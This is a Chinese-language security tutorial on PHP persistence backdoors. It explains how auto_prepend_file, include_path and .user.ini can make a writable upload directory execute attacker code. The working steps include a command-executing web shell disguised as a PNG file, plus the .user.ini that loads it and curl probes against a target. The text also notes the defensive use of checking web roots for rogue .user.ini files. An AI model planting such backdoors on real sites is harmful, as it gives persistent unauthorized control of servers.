PHP 后门
========================================

本节导学
----------------------------------------
学完这一节，你能在没有文件上传、没有命令执行点的 PHP 站点上，用配置文件留下一个持久入口，能说清 ``auto_prepend_file``、``include_path``、``.user.ini`` 三者各自的生效条件，并能根据目标的 SAPI 判断哪一种可行。
前置知识：PHP 配置分层（php.ini、``.user.ini``、``.htaccess``）见 ``language/php/config``；``.htaccess`` 注入见 ``language/php/htaccess``。
真实工作中这项技能用在两处：拿到目录写权限后做持久化；应急时检查 Web 根目录里是否被塞进异常的 ``.user.ini``。

原理
----------------------------------------
PHP 每个请求都要经过"启动 → 编译 → 执行 → 关闭"四段生命周期，配置项在启动阶段读入。``auto_prepend_file`` 的作用是：在编译任何被请求的脚本之前，先把指定文件当作 PHP 代码执行一遍，行为等价于在每个脚本开头写了一句 ``require``。

生活化的类比：这像写字楼的门禁。正常访客要在前台登记（业务脚本拿参数、做校验），而 ``auto_prepend_file`` 是一个"所有人进楼前都先过一次的闸机"。运维为了统一注入统计代码、鉴权钩子而装了它；拿到配置写权限的人，就能把闸机改成自己的读卡器——不需要改任何业务文件，每次请求都会顺手执行他的代码。

因果链压成一句：``auto_prepend_file`` 属于 ``PHP_INI_PERDIR`` 级配置 → 每个目录允许用 ``.user.ini`` 覆盖 → FastCGI 模式下 PHP 会读取脚本同目录的 ``.user.ini`` → 该文件由 Web 进程读取而非由 Web 服务器解析 → 只要目录可写，就得到一个"不是 PHP 文件、却能执行 PHP"的入口。

为什么这样比直接传马更隐蔽：``.user.ini`` 后缀不在任何 Web 服务器默认的 PHP 解析列表中，也没有 ``<?php`` 标记，内容只是一行 ``auto_prepend_file=xxx``，静态扫描和人工翻目录都容易漏。

分类与判断
----------------------------------------
按落点分三类，判据各不相同。
- php.ini 级：直接改主配置文件，判据是"有配置写权限"，影响全站所有目录，最粗暴也最容易发现。
- ``.user.ini`` 级：放在目标脚本同目录，判据是"目标以 FastCGI 或 CGI 方式运行 PHP 且目录可写"，粒度是目录，最实用。
- ``.htaccess`` 级：放在 Apache 目录，判据是"Apache 且 ``AllowOverride`` 放开了 ``FileInfo`` 与 ``Options``"，粒度是目录，见 ``language/php/htaccess``。

按生效面分两类。
- 前置注入（``auto_prepend_file``）：请求任何脚本前执行，覆盖全部 PHP 文件。
- 后置注入（``auto_append_file``）：脚本执行完追加，适合在屏蔽感强的页面上做无感执行。

按载荷位置分两类。
- 本地文件：``auto_prepend_file=/tmp/x.php`` 或相对路径，依赖 ``include_path`` 与工作目录。
- 远程与伪协议：``auto_prepend_file=data://text/plain;base64,PAYLOAD``，需要 ``allow_url_include=On``。

前置知识速查
----------------------------------------
- 配置级别决定能否覆盖：``PHP_INI_SYSTEM`` 只能在 php.ini 改，``PHP_INI_PERDIR`` 允许 ``.user.ini`` 与 ``.htaccess`` 覆盖，``PHP_INI_ALL`` 还能 ``ini_set``。``auto_prepend_file`` 是 ``PHP_INI_PERDIR``。
- ``.user.ini`` 的启用条件：``user_ini.filename`` 默认 ``.user.ini``；只有 CGI 与 FastCGI 的 SAPI 会读它，``mod_php`` 与 ``cli-server`` 都不读。
- 缓存时间：``user_ini.cache_ttl`` 默认 300 秒，写完不是立刻生效，等一轮或重启 php-fpm。
- 相对路径解析顺序：先当前工作目录，再 ``include_path``，最后脚本所在目录。
- include_path 的语义：``include 'x.php'`` 用相对路径时，按 ``include_path`` 里列出的目录依次查找，先命中先执行。

环境准备
----------------------------------------
- 起一个 FastCGI 环境：``docker run --rm -d -p PORT:80 -v SOURCE_DIR:/var/www/html php:7.4-fpm``，前面挂 nginx，或直接用官方 fpm 镜像加一个 ``cgi-fcgi`` 调用测试。
- 准备可写目录：``chown -R www-data SOURCE_DIR/upload``，模拟"只有上传目录可写"的现状。
- 本地对照实验用 CLI：``php -d auto_prepend_file=/tmp/pre.php target.php``，无需 Web 环境即可验证前置执行。
- 观察手段：``tail -f /var/log/nginx/error.log``，以及一个往文件写标记的 prepend 脚本。

第一步：在 CLI 上确认前置执行
----------------------------------------
先用解释器把机制跑通，避免被 Web 层干扰。
::

    # /tmp/pre.php
    <?php file_put_contents('/tmp/hit.txt', 'prepend ran ' . date('c') . "\n", FILE_APPEND);

    # 被请求的业务文件
    <?php echo "business body\n";

    php -d auto_prepend_file=/tmp/pre.php body.php

应看到：先输出 ``business body``，同时 ``/tmp/hit.txt`` 多了一行 ``prepend ran``。判读要点：业务文件本身没有任何 include，标记照样出现，说明执行来自配置而不是代码。

第二步：验证 include_path 劫持
----------------------------------------
这一步解释"为什么后门文件不必放在网站目录里"。
::

    mkdir -p /tmp/libdir /var/www/html/lib
    echo '<?php echo "evil lib\n";' > /tmp/libdir/common.php
    echo '<?php echo "normal lib\n";' > /var/www/html/lib/common.php

    # 业务代码里写的是 include 'common.php';
    php -d include_path='/tmp/libdir' -r 'include "common.php";'

应看到：输出 ``evil lib``。判读要点：同一条 ``include`` 语句，实际加载的文件由 ``include_path`` 决定，所以只控制配置就能劫持一批相对路径引用。

第三步：用 .user.ini 拿下整个上传目录
----------------------------------------
前提是目标为 FastCGI 且该目录可写。上传两个文件：一个是载荷，一个是配置。
::

    # 先传 anto.png（内容其实是 PHP），落在 upload/anto.png
    <?php system($_GET['c']); ?>

    # 再传 .user.ini，落在 upload/.user.ini
    auto_prepend_file=anto.png

应看到：访问 ``http://TARGET/upload/anything.php?c=id`` 时先执行 ``anto.png`` 里的代码，再执行业务页面；把 ``anything.php`` 换成目录里任意 PHP 文件都成立。判读要点：后缀无关紧要，``auto_prepend_file`` 不检查扩展名，只看文件内容。

第四步：判断目标站点属于哪种 SAPI
----------------------------------------
决定走 ``.user.ini`` 还是 ``.htaccess``。
::

    # 方式一：看响应头与已知特征
    curl -sI http://TARGET/index.php

    # 方式二：如果存在 phpinfo，直接搜 Server API
    curl -s http://TARGET/phpinfo.php | grep -i "Server API"

    # 方式三：盲测，先放 .user.ini 再请求同目录任意 php
    curl -s http://TARGET/upload/index.php

应看到：``Server API`` 为 ``FPM/FastCGI`` 时 ``.user.ini`` 路线可行；为 ``Apache 2.0 Handler`` 时改走 ``.htaccess`` 的 ``php_value auto_prepend_file``；为 ``Built-in HTTP server`` 时两条都不生效，只能找别的落点。

第五步：把入口做成"可撤可验"
----------------------------------------
实操里必须能证明自己来过、也能干净退出。
::

    # 载荷改成可开关的形态，只留一个触发参数
    <?php if (isset($_GET['k']) && $_GET['k'] === 'TOKEN') { echo "marked\n"; } ?>

    # 验证
    curl -s "http://TARGET/upload/a.php?k=TOKEN"

    # 清理：删掉 .user.ini 与载荷，等 cache_ttl 过期后复验
    rm -f upload/.user.ini upload/anto.png

应看到：带参数时返回 ``marked``，删文件后请求恢复原样。判读要点：删掉 ``.user.ini`` 但没等缓存过期时，入口仍然存在，这段时间差是最容易误判"已清除"的地方。

验证与判读
----------------------------------------
- 成功的硬证据是"业务文件未被改动，但请求返回里出现了自己的标记"，而不是某个页面能打开。
- 失败时先查三件事：SAPI 是否为 FastCGI、目录是否真的可写、``user_ini.cache_ttl`` 是否已经过去。
- 配置生效范围要看目录：``.user.ini`` 只影响所在目录及其子目录，父目录不受影响。
- 想确认到底读到了哪个文件，在载荷里输出 ``__FILE__`` 与 ``getcwd()``，比猜路径快得多。

常见坑
----------------------------------------
- 现象：``.user.ini`` 传上去了完全不生效。原因：目标是 ``mod_php`` 或内置服务器，这两者不读 user_ini 文件。
- 现象：等了十分钟才生效。原因：``user_ini.cache_ttl`` 默认 300 秒，且是每个目录独立计时。
- 现象：配置生效但载荷报 404 或空执行。原因：``auto_prepend_file`` 写的是相对路径，解析到了别的工作目录，改用绝对路径。
- 现象：上传的 ``.user.ini`` 被重命名成 ``user.ini``。原因：上传组件过滤了点号开头的文件名，先确认落盘名再写配置。
- 现象：``data://`` 载荷不执行。原因：``allow_url_include`` 默认关闭，且 PHP 5.2 之后该选项受限，优先用本地文件。
- 现象：写了载荷但访问任意页面都 500。原因：载荷里有语法错误，前置执行失败会连带整个请求失败，先本地 ``php -l`` 校验。

练习
----------------------------------------
1. 在 CLI 上验证 ``auto_append_file``，说明它与前置注入在输出顺序上的差别
2. 在 php-fpm 环境里用 ``.user.ini`` 让 ``upload/`` 下所有 PHP 页面都输出一行标记，并记录生效耗时
3. 目标改成 ``mod_php``，用 ``.htaccess`` 达到同样效果，写出完整文件内容
4. 只允许写一个文件、不允许改文件名时，设计一个不依赖 ``.user.ini`` 的落点
5. 组合题：``open_basedir`` 已开启且包含 ``upload/``，验证本页入口是否仍成立，并说明限制点在哪

小结
----------------------------------------
原理：``auto_prepend_file`` 在编译业务脚本前执行指定文件，属 ``PHP_INI_PERDIR``，可被目录级配置覆盖。
判据：目录可写加 FastCGI 就试 ``.user.ini``，``mod_php`` 就试 ``.htaccess``，远程载荷还要看 ``allow_url_include``。
动作：先写载荷再写配置，用业务页面上的标记验证，最后按目录和缓存时间清理。

参考链接
----------------------------------------
- `PHP: 核心 php.ini 配置指令 <https://www.php.net/manual/en/ini.core.php>`_
- `PHP: 配置文件与扫描路径 <https://www.php.net/manual/en/configuration.file.php>`_
- `PHP: user_ini 与 .user.ini 文件 <https://www.php.net/manual/en/configuration.file.per-user.php>`_